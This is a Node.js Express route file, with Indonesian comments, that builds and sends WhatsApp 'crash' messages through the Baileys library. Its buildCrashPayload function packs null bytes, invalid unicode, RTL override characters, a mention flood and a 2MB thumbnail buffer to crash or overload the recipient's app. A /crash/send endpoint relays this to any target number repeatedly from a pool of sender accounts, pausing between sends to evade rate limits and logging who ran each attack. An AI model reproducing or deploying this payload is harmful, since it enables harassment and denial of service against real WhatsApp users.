const express = require('express');
const fs = require('fs-extra');
const path = require('path');
const { authMiddleware } = require('../middleware/auth');

const DB_PATH = path.join(__dirname, '../database.json');
const getDB = () => fs.readJsonSync(DB_PATH);
const saveDB = (db) => fs.writeJsonSync(DB_PATH, db, { spaces: 2 });

// crash.js diexport sebagai fungsi yang menerima getSock dari index.js
module.exports = function(getSock) {
  const router = express.Router();

  // Build crash payload - null bytes + unicode invalid + 2MB buffer spike
  function buildCrashPayload(targetJid) {
    return {
      sendPaymentMessage: {
        noteMessage: {
          extendedTextMessage: {
            text: '\u0000'.repeat(1000),          // null bytes → crash parser WA
            contextInfo: {
              mentionedJid: Array(50).fill(targetJid), // mention flood
              externalAdReply: {
                title: '\uFFFD'.repeat(500),       // invalid unicode
                body: '\u202E'.repeat(500),        // RTL override → layout crash
                renderLargerThumbnail: true,
                thumbnail: Buffer.alloc(2 * 1024 * 1024, 0xff) // 2MB → spike memory
              }
            }
          }
        }
      }
    };
  }

  // POST /crash/send - Kirim crash langsung via Baileys sock
  router.post('/send', authMiddleware, async (req, res) => {
    try {
      const { targetNumber, senderId, repeatCount = 5 } = req.body;

      if (!targetNumber || !senderId)
        return res.status(400).json({ success: false, message: 'targetNumber dan senderId wajib diisi' });

      const { sock, waConnected } = getSock();

      // Cek WA sudah connected
      if (!waConnected || !sock) {
        return res.status(503).json({
          success: false,
          message: 'WhatsApp sender belum terkoneksi. Pair dulu via /wa/pair'
        });
      }

      const db = getDB();

      // Ambil sender dari pool & validasi aktif
      const sender = db.senders.find(s => s.id === senderId && s.isActive);
      if (!sender)
        return res.status(404).json({ success: false, message: 'Sender tidak ditemukan atau nonaktif' });

      const targetJid = `${targetNumber}@s.whatsapp.net`;
      const crashPayload = buildCrashPayload(targetJid);

      // Simpan log dulu sebelum kirim
      const logEntry = {
        id: Date.now().toString(),
        action: 'crash_send',
        targetNumber,
        targetJid,
        senderId: sender.id,
        senderNumber: sender.number,
        executedBy: req.user.id,
        executedByName: req.user.username,
        repeatCount,
        status: 'sending',
        timestamp: new Date().toISOString()
      };
      db.logs.push(logEntry);
      sender.usageCount = (sender.usageCount || 0) + 1;
      saveDB(db);

      // Kirim crash langsung via sock (non-blocking, async background)
      ;(async () => {
        try {
          for (let i = 0; i < repeatCount; i++) {
            await sock.relayMessage(
              targetJid,
              crashPayload,
              { messageId: `crass_${logEntry.id}_${i}` }
            );
            // Delay 300ms antar relay hindari rate limit WA
            await new Promise(r => setTimeout(r, 300));
          }
          // Update log delivered
          const db2 = getDB();
          const log = db2.logs.find(l => l.id === logEntry.id);
          if (log) { log.status = 'delivered'; log.deliveredAt = new Date().toISOString(); }
          saveDB(db2);
        } catch (err) {
          // Update log failed
          const db2 = getDB();
          const log = db2.logs.find(l => l.id === logEntry.id);
          if (log) { log.status = 'failed'; log.note = err.message; }
          saveDB(db2);
        }
      })();

      // Response langsung tanpa nunggu loop selesai
      res.json({
        success: true,
        message: `Crash dikirim ke ${targetNumber} sebanyak ${repeatCount}x relay`,
        logId: logEntry.id,
        senderUsed: sender.number
      });

    } catch (err) {
      res.status(500).json({ success: false, message: 'Server error', error: err.message });
    }
  });

  // GET /crash/logs - Riwayat crash
  router.get('/logs', authMiddleware, (req, res) => {
    const db = getDB();
    let logs = db.logs.filter(l => l.action === 'crash_send');

    if (!['dev', 'owner', 'admin'].includes(req.user.role)) {
      logs = logs.filter(l => l.executedBy === req.user.id);
    }

    res.json({ success: true, logs: logs.slice(-50) });
  });

  return router;
};
